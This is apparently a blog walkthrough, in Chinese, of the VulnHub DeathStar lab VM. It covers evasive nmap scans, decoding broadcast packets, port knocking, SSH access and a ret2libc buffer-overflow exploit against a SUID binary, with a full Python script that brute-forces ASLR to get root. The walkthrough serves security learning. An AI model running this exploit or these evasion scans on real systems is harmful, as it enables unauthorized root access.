---
date: 2025-05-26T16:31:33+08:00
title : 'VulnHub-DeathStar'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -p- 192.168.31.89 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-26 04:54 EDT
Nmap scan report for deathStar1 (192.168.31.89)
Host is up (0.00041s latency).
All 65535 scanned ports on deathStar1 (192.168.31.89) are in ignored states.
Not shown: 65535 filtered tcp ports (no-response)
MAC Address: 00:0C:29:07:70:2C (VMware)

Nmap done: 1 IP address (1 host up) scanned in 26.49 seconds
```

扫出来的结果很奇怪，然后我在详细信息扫描也不能获得什么信息

绕 waf

```text
$ sudo nmap -f -p- 192.168.31.151 --min-rate 5000 -oN nmapscan/ports
```

分片的数据包发送

```text
$ sudo nmap -r --source-port 53 -p- 192.168.31.151 --min-rate 5000 -oN nmapscan/ports
```

伪装成 dns 服务器进行扫描,-r 按照顺序

```text
$ nmap --scanflags URG,PSH,FIN -p- 192.168.31.151 --min-rate 5000 -oN nmapscan/ports
```

有的防火墙只会拦截 SYN 的扫描

```text
$ tshark -i eth0 -f 'host 192.168.31.89'
Capturing on 'eth0'
    1 0.000000000 192.168.31.89 → 255.255.255.255 UDP 139 53494 → 357 Len=97
    2 0.002234267 192.168.31.89 → 255.255.255.255 UDP 514 41101 → 160 Len=472
    3 61.013749517 192.168.31.89 → 255.255.255.255 UDP 139 33534 → 357 Len=97
    4 61.015639483 192.168.31.89 → 255.255.255.255 UDP 514 39152 → 160 Len=472
    5 120.504417000 192.168.31.89 → 255.255.255.255 UDP 514 42373 → 160 Len=472
    6 120.504884149 192.168.31.89 → 255.255.255.255 UDP 139 57610 → 357 Len=97
    7 181.160790173 192.168.31.89 → 255.255.255.255 UDP 514 39344 → 160 Len=472
    8 181.162711257 192.168.31.89 → 255.255.255.255 UDP 139 45257 → 357 Len=97
    9 240.627716159 192.168.31.89 → 255.255.255.255 UDP 139 33581 → 357 Len=97
   10 240.629321512 192.168.31.89 → 255.255.255.255 UDP 514 60315 → 160 Len=472
```

周期性的发包

```text
$ tshark -i eth0 -f 'host 192.168.31.89' -w tmp.pcap
Capturing on 'eth0'
2 ^C

$ tshark -r tmp.pcap
    1 0.000000000 192.168.31.89 → 255.255.255.255 UDP 514 60817 → 160 Len=472
    2 0.001474661 192.168.31.89 → 255.255.255.255 UDP 139 33687 → 357 Len=97


$ tshark -r tmp.pcap -T fields -e data
0a5468616e6b7320746f20746865207375636365737366756c204f7065726174696f6e20536b79686f6f6b2c2074686520526562656c20416c6c69616e63650a676f7420736f6d6520706c616e7320666f7220746865206e657720776561706f6e206f66207468652047616c616374696320456d706972652e2057650a6b6e6f772074686174207468657265206973206120736d616c6c206f70656e696e6720746861742077652063616e206578706c6f7265207468726f75676820610a746865726d616c20657868617573742074686174206973206469726563746c7920636f6e6e656374656420746f20746865204d61696e2052656163746f72206f66207468650a446561746820537461722e205468652073757065726c617365722074616b65732031343430206d696e7574657320746f2072656c6f61642e0a4974206973207665727920696d706f7274616e7420746f206f6273657276652027746869732077696e646f772720696e206f7264657220746f207265636f7665722074686520626c75657072696e742e0a5468697320697320626563617573652c206974206973206f6e6c7920706f737369626c6520746f206d616b6520616e20617474656d7074206576657279203630207365636f6e64732e0a
0a0a436f646520746f2061636365737320746865204465617468205374617220426c75657072696e740a77697468696e207468652074696d652069742074616b657320746f2072656c6f61642069733a202044532d31404f425320202020200a0a
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
Code to access the Death Star Blueprint
within the time it takes to reload is:  DS-1@OBS

Thanks to the successful Operation Skyhook, the Rebel Alliance
got some plans for the new weapon of the Galactic Empire. We
know that there is a small opening that we can explore through a
thermal exhaust that is directly connected to the Main Reactor of the
Death Star. The superlaser takes 1440 minutes to reload.
It is very important to observe 'this window' in order to recover the blueprint.
This is because, it is only possible to make an attempt every 60 seconds.

$ nc -u 192.168.31.89 1440
help

Wrong Code!!
We'll notify Commander Tarkin of this offense.

$ echo 'DS-1@OBS' |nc -u 192.168.31.89 1440 >> tmp

$ cat tmp| base64 -d >> tmp2

$ file tmp2
tmp2: JPEG image data, JFIF standard 1.01, resolution (DPI), density 300x300, segment length 16, baseline, precision 8, 900x688, components 3
```

![截图 3](assets/003.png)

```text
$ knock 192.168.31.89 197 719 801 983 -v
hitting tcp 192.168.31.89:197
hitting tcp 192.168.31.89:719
hitting tcp 192.168.31.89:801
hitting tcp 192.168.31.89:983

$ nmap -p 10110 192.168.31.89 -oN nmapscan/ports -sV
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-26 05:18 EDT
Nmap scan report for deathStar1 (192.168.31.89)
Host is up (0.00030s latency).

PORT      STATE SERVICE VERSION
10110/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
MAC Address: 00:0C:29:07:70:2C (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 0.31 seconds

$ ssh root@192.168.31.89 -p 10110
The authenticity of host '[192.168.31.89]:10110 ([192.168.31.89]:10110)' can't be established.
ECDSA key fingerprint is SHA256:oXn/1IjNjNv4INght0MV2FrWXVvTB4QNM9Bx1aRRLos.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[192.168.31.89]:10110' (ECDSA) to the list of known hosts.

██████╗ ███████╗ █████╗ ████████╗██╗  ██╗███████╗████████╗ █████╗ ██████╗
██╔══██╗██╔════╝██╔══██╗╚══██╔══╝██║  ██║██╔════╝╚══██╔══╝██╔══██╗██╔══██╗
██║  ██║█████╗  ███████║   ██║   ███████║███████╗   ██║   ███████║██████╔╝
██║  ██║██╔══╝  ██╔══██║   ██║   ██╔══██║╚════██║   ██║   ██╔══██║██╔══██╗
██████╔╝███████╗██║  ██║   ██║   ██║  ██║███████║   ██║   ██║  ██║██║  ██║
╚═════╝ ╚══════╝╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝

Devoloped by Galen Walton Erso
System's user: erso
Pass Hint: My wife's first name plus the year (BBY) she died.

Glory to the Empire - Project DS-1: Orbital Battle Station


root@192.168.31.89's password:

Pass Hint: My wife's first name plus the year (BBY) she died.
```

![截图 4](assets/004.png)

最终凭证 erso:lyra13

```text
erso@deathStar1:~$ cat warning.txt

Message from GALEN ERSO:

This is your chance. Destroy the plans of the Galactic Empire. I know that Lord Vader will not like this at all. But, this will be my chance for redemption. I hope you have enough knowledge to help destroy this new weapon.

Explore the system and get 'root access' to read the secret message located at '/root/message.txt'.

Hack or fail!!

$ scp -P 10110 linpeas.sh erso@192.168.31.89:/tmp

╔══════════╣ SUID - Check easy privesc, exploits and write perms
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sudo-and-suid
-rwsr-xr-x 1 root root 44K Feb 16  2014 /usr/bin/chfn  --->  SuSE_9.3/10
-rwsr-xr-x 1 root root 36K Feb 16  2014 /usr/bin/chsh
-rwsr-xr-x 1 root root 65K Feb 16  2014 /usr/bin/gpasswd
-rwsr-xr-x 1 root root 18K May  7  2014 /usr/bin/traceroute6.iputils
-rwsr-sr-x 1 daemon daemon 46K Oct 21  2013 /usr/bin/at  --->  RTru64_UNIX_4.0g(CVE-2002-1614)
-rwsr-xr-x 1 root root 31K Feb 16  2014 /usr/bin/newgrp  --->  HP-UX_10.20
-rwsr-xr-x 1 root root 154K Feb 10  2014 /usr/bin/sudo  --->  check_if_the_sudo_version_is_vulnerable
-rwsr-xr-x 1 root root 72K Oct 21  2013 /usr/bin/mtr
-rwsr-xr-x 1 root root 18K Feb 11  2014 /usr/bin/pkexec  --->  Linux4.10_to_5.1.17(CVE-2019-13272)/rhel_6(CVE-2011-1485)/Generic_CVE-2021-4034
-rwsr-xr-x 1 root root 45K Feb 16  2014 /usr/bin/passwd  --->  Apple_Mac_OSX(03-2006)/Solaris_8/9(12-2004)/SPARC_8/9/Sun_Solaris_2.3_to_2.5.1(02-1997)
-rwsr-xr-x 1 root root 5.4K Feb 25  2014 /usr/lib/eject/dmcrypt-get-device
-rwsr-xr-x 1 root root 9.6K Feb 11  2014 /usr/lib/policykit-1/polkit-agent-helper-1
-rwsr-xr-- 1 root messagebus 323K Jul  3  2014 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 9.4K Apr 12  2014 /usr/lib/pt_chown  --->  GNU_glibc_2.1/2.1.1_-6(08-1999)
-rwsr-xr-x 1 root root 482K May 12  2014 /usr/lib/openssh/ssh-keysign
-rwsr-sr-x 1 libuuid libuuid 18K Jun  3  2014 /usr/sbin/uuidd
-rwsr-xr-- 1 root dip 316K Jan 22  2013 /usr/sbin/pppd  --->  Apple_Mac_OSX_10.4.8(05-2007)
-rwsr-xr-x 1 root root 35K Feb 16  2014 /bin/su
-rwsr-xr-x 1 root root 43K May  7  2014 /bin/ping6
-rwsr-xr-x 1 root root 30K Dec 16  2013 /bin/fusermount
-rwsr-xr-x 1 root root 7.2K Nov  7  2019 /bin/dartVader (Unknown SUID binary!)
-rwsr-xr-x 1 root root 67K Jun  3  2014 /bin/umount  --->  BSD/Linux(08-1996)
-rwsr-xr-x 1 root root 87K Jun  3  2014 /bin/mount  --->  Apple_Mac_OSX(Lion)_Kernel_xnu-1699.32.7_except_xnu-1699.24.8
-rwsr-xr-x 1 root root 39K May  7  2014 /bin/ping


-rwsr-xr-x 1 root root 7.2K Nov  7  2019 /bin/dartVader (Unknown SUID binary!)

$ scp -P 10110 erso@192.168.31.89:/bin/dartVader .

$ pwndbg dartVader
Reading symbols from dartVader...
(No debugging symbols found in dartVader)
pwndbg: loaded 188 pwndbg commands and 47 shell commands. Type pwndbg [--shell | --all] [filter] for a list.
pwndbg: created $rebase, $base, $hex2ptr, $argv, $envp, $argc, $environ, $bn_sym, $bn_var, $bn_eval, $ida GDB functions (can be used with print/break)
------- tip of the day (disable with set show-tips off) -------
Use GDB's pi command to run an interactive Python console where you can use Pwndbg APIs like pwndbg.aglib.memory.read(addr, len), pwndbg.aglib.memory.write(addr, data), pwndbg.aglib.vmmap.get() and so on!
pwndbg> checksec
File:     /home/dingtom/dartVader
Arch:     i386
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
```

canary 是一种栈保护机制，位于缓冲区和关键控制数据，如果攻击着利用缓冲区溢出，会覆盖 canary 的值，运行时会检查，如果值被更改就是被不正常的

```text
pwndbg> disassemble main
Dump of assembler code for function main:
   0x0804844d <+0>:     push   ebp
   0x0804844e <+1>:     mov    ebp,esp
   0x08048450 <+3>:     and    esp,0xfffffff0
   0x08048453 <+6>:     sub    esp,0x50 // 80 字节
   0x08048456 <+9>:     cmp    DWORD PTR [ebp+0x8],0x1
   0x0804845a <+13>:    jne    0x8048470 <main+35>
   0x0804845c <+15>:    mov    DWORD PTR [esp+0x4],0x8048520
   0x08048464 <+23>:    mov    DWORD PTR [esp],0x1
   0x0804846b <+30>:    call   0x8048340 <errx@plt>
   0x08048470 <+35>:    mov    eax,DWORD PTR [ebp+0xc]
   0x08048473 <+38>:    add    eax,0x4
   0x08048476 <+41>:    mov    eax,DWORD PTR [eax]
   0x08048478 <+43>:    mov    DWORD PTR [esp+0x4],eax
   0x0804847c <+47>:    lea    eax,[esp+0x10]
   0x08048480 <+51>:    mov    DWORD PTR [esp],eax
   0x08048483 <+54>:    call   0x8048310 <strcpy@plt> // 不安全的函数
   0x08048488 <+59>:    leave
   0x08048489 <+60>:    ret
End of assembler dump.

erso@deathStar1:~$ /bin/dartVader $(python3 -c "print('A'*50)")
erso@deathStar1:~$ /bin/dartVader $(python3 -c "print('A'*100)")
Segmentation fault (core dumped)
erso@deathStar1:~$ dmesg | tail
[   10.770938] audit: type=1400 audit(1748296760.474:8): apparmor="STATUS" operation="profile_replace" profile="unconfined" name="/sbin/dhclient" pid=929 comm="apparmor_parser"
[   10.770947] audit: type=1400 audit(1748296760.474:9): apparmor="STATUS" operation="profile_replace" profile="unconfined" name="/usr/lib/NetworkManager/nm-dhcp-client.action" pid=929 comm="apparmor_parser"
[   10.770955] audit: type=1400 audit(1748296760.474:10): apparmor="STATUS" operation="profile_replace" profile="unconfined" name="/usr/lib/connman/scripts/dhclient-script" pid=929 comm="apparmor_parser"
[   10.771109] audit: type=1400 audit(1748296760.474:11): apparmor="STATUS" operation="profile_replace" profile="unconfined" name="/usr/lib/NetworkManager/nm-dhcp-client.action" pid=929 comm="apparmor_parser"
[   10.883367] init: Failed to spawn thermald main process: unable to execute: No such file or directory
[   11.531337] ip_tables: (C) 2000-2006 Netfilter Core Team
[   11.575949] ip6_tables: (C) 2000-2006 Netfilter Core Team
[   11.781112] init: plymouth-upstart-bridge main process ended, respawning
[ 1303.360446] show_signal_msg: 9 callbacks suppressed
[ 1303.360449] dartVader[1628]: segfault at 41414141 ip 41414141 sp bf828010 error 14

$ readelf -W -l dartVader
```

Elf 文件类型为 EXEC (可执行文件)

```text
Entry point 0x8048350
There are 9 program headers, starting at offset 52
```

程序头：

```text
  Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
  PHDR           0x000034 0x08048034 0x08048034 0x00120 0x00120 R E 0x4
  INTERP         0x000154 0x08048154 0x08048154 0x00013 0x00013 R   0x1
      [Requesting program interpreter: /lib/ld-linux.so.2]
  LOAD           0x000000 0x08048000 0x08048000 0x00648 0x00648 R E 0x1000
  LOAD           0x000f08 0x08049f08 0x08049f08 0x0011c 0x00120 RW  0x1000
  DYNAMIC        0x000f14 0x08049f14 0x08049f14 0x000e8 0x000e8 RW  0x4
  NOTE           0x000168 0x08048168 0x08048168 0x00044 0x00044 R   0x4
  GNU_EH_FRAME   0x00056c 0x0804856c 0x0804856c 0x0002c 0x0002c R   0x4
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
  GNU_RELRO      0x000f08 0x08049f08 0x08049f08 0x000f8 0x000f8 R   0x1

 Section to Segment mapping:
```

段节...

```text
   00
   01     .interp
   02     .interp .note.ABI-tag .note.gnu.build-id .gnu.hash .dynsym .dynstr .gnu.version .gnu.version_r .rel.dyn .rel.plt .init .plt .text .fini .rodata .eh_frame_hdr .eh_frame
   03     .init_array .fini_array .jcr .dynamic .got .got.plt .data .bss
   04     .dynamic
   05     .note.ABI-tag .note.gnu.build-id
   06     .eh_frame_hdr
   07
   08     .init_array .fini_array .jcr .dynamic .got

$ scanelf -e dartVader
 TYPE   STK/REL/PTL FILE
ET_EXEC RW- R-- RW- dartVader

erso@deathStar1:~$ ldd /bin/dartVader
        linux-gate.so.1 =>  (0xb77a9000)
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb75ed000)
        /lib/ld-linux.so.2 (0xb77ab000)
```

libc 标准 c 库，包含大量内存管理，字符串处理，文件操作，数学计算，系统调用等

我们可以使用 ret2libc 的方式，因为有 NIX，我们这样就不需要执行代码了

```text
erso@deathStar1:~$ cat /proc/sys/kernel/randomize_va_space
2
```

开启了地址完全随机化

但是这个系统是 32 位的

```text
erso@deathStar1:~$ ldd /bin/dartVader
        linux-gate.so.1 =>  (0xb7784000)
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb75c8000)
        /lib/ld-linux.so.2 (0xb7786000)
erso@deathStar1:~$
erso@deathStar1:~$ ldd /bin/dartVader
        linux-gate.so.1 =>  (0xb7767000)
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb75ab000)
        /lib/ld-linux.so.2 (0xb7769000)
erso@deathStar1:~$ ldd /bin/dartVader
        linux-gate.so.1 =>  (0xb7753000)
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb7597000)
        /lib/ld-linux.so.2 (0xb7755000)
erso@deathStar1:~$ ldd /bin/dartVader
        linux-gate.so.1 =>  (0xb77ab000)
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb75ef000)
        /lib/ld-linux.so.2 (0xb77ad000)
```

可以看到差别不大

```text
erso@deathStar1:~$ readelf -s /lib/i386-linux-gnu/libc.so.6 | grep -E "(system|exit)@@"
   111: 00033690    58 FUNC    GLOBAL DEFAULT   12 __cxa_at_quick_exit@@GLIBC_2.10
   139: 00033260    45 FUNC    GLOBAL DEFAULT   12 exit@@GLIBC_2.0
   554: 000b8634    24 FUNC    GLOBAL DEFAULT   12 _exit@@GLIBC_2.0
   609: 0011e780    56 FUNC    GLOBAL DEFAULT   12 svc_exit@@GLIBC_2.0
   620: 00040310    56 FUNC    GLOBAL DEFAULT   12 __libc_system@@GLIBC_PRIVATE
   645: 00033660    45 FUNC    GLOBAL DEFAULT   12 quick_exit@@GLIBC_2.10
   868: 00033490    84 FUNC    GLOBAL DEFAULT   12 __cxa_atexit@@GLIBC_2.1.3
  1443: 00040310    56 FUNC    WEAK   DEFAULT   12 system@@GLIBC_2.0
  1492: 000fb610    62 FUNC    GLOBAL DEFAULT   12 pthread_exit@@GLIBC_2.0
  2243: 00033290    77 FUNC    WEAK   DEFAULT   12 on_exit@@GLIBC_2.0
  2386: 000fc180     2 FUNC    GLOBAL DEFAULT   12 __cyg_profile_func_exit@@GLIBC_2.2

erso@deathStar1:~$ strings -t x /lib/i386-linux-gnu/libc.so.6 | grep /bin/sh
 162d4c /bin/sh
```

​​-t​​：显示每个字符串在文件中的 ​​偏移量（offset）​​。

​​x​​：指定偏移量以 ​​十六进制（hex）​​ 格式显示（其他选项：d 十进制，o 八进制）。

```text
$ msf-pattern_create -l 100
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A

$ ./dartVader Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
zsh: segmentation fault  ./dartVader

$ dmesg| tail
[    7.897608] br-223ad2215bca: port 5(vethe84bb46) entered disabled state
[    7.997518] eth0: renamed from veth79e8cf4
[    7.998648] docker0: port 1(vethcd4cf18) entered blocking state
[    7.998651] docker0: port 1(vethcd4cf18) entered forwarding state
[    8.181475] rfkill: input handler disabled
[   35.359069] systemd-journald[529]: Time jumped backwards, rotating.
[  301.517210] rfkill: input handler enabled
[  302.721147] rfkill: input handler disabled
[ 2713.117639] dartVader[11011]: segfault at 63413563 ip 0000000063413563 sp 00000000ffdf9f20 error 14 likely on CPU 4 (core 4, socket 0)
[ 2713.117649] Code: Unable to access opcode bytes at 0x63413539.

$ msf-pattern_offset -l 100 -q 0x63413539
[*] No exact matches, looking for likely candidates...
[+] Possible match at offset 76 (adjusted [ little-endian: -42 | big-endian: 783318 ] ) byte offset 0
```

经过测试就是 76

```text
        libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xb75c8000)
  1443: 00040310    56 FUNC    WEAK   DEFAULT   12 system@@GLIBC_2.0
   139: 00033260    45 FUNC    GLOBAL DEFAULT   12 exit@@GLIBC_2.0

exp.py
#!/usr/bin/env python3
from struct import pack
from subprocess import call

offset = b'A' * 76
libc = 0xb75c8000
system = pack("<I",(libc + 0x0040310))
exit = pack("<I",(libc + 0x0033260))
sh = pack("<I",(libc + 0x162d4c))
buff = offset + system + exit + sh

proc = b'/bin/dartVader'
for i in range(600):
    print ("[*]Now " + str(i))
    ret = call([proc,buff])
    if ret == 0:
        print ("[+] Success!")
else:
    print ("[-] Fail!")


erso@deathStar1:~$ python /tmp/exp.py
[*]Now 0
[*]Now 1
[*]Now 2
[*]Now 3
[*]Now 4
[*]Now 5
[*]Now 6
[*]Now 7
[*]Now 8
[*]Now 9
[*]Now 10
[*]Now 11
[*]Now 12
# id
uid=1000(erso) gid=1000(erso) euid=0(root) groups=0(root),1000(erso)

root@deathStar1:~# cat message.txt
Art by Shanaka Dias
                    .==.
                   ()''()-.
        .---.       ;--; /
      .'_:___". _..'.  __'.
      |__ --==|'-''' \'...;
      [  ]  :[|       |---\
      |__| I=[|     .'    '.
      / / ____|     :       '._
     |-/.____.'      | :       :
snd /___\ /___\      '-'._----'

-------------------------------------

Congratulations!!
You helped me destroy the empire's weapon.

-------------------------------------
If you had fun, love to get your feedback.
Send me a tweet @mrhenrike  ;)

Until the next VM and "May the force be with you"
```
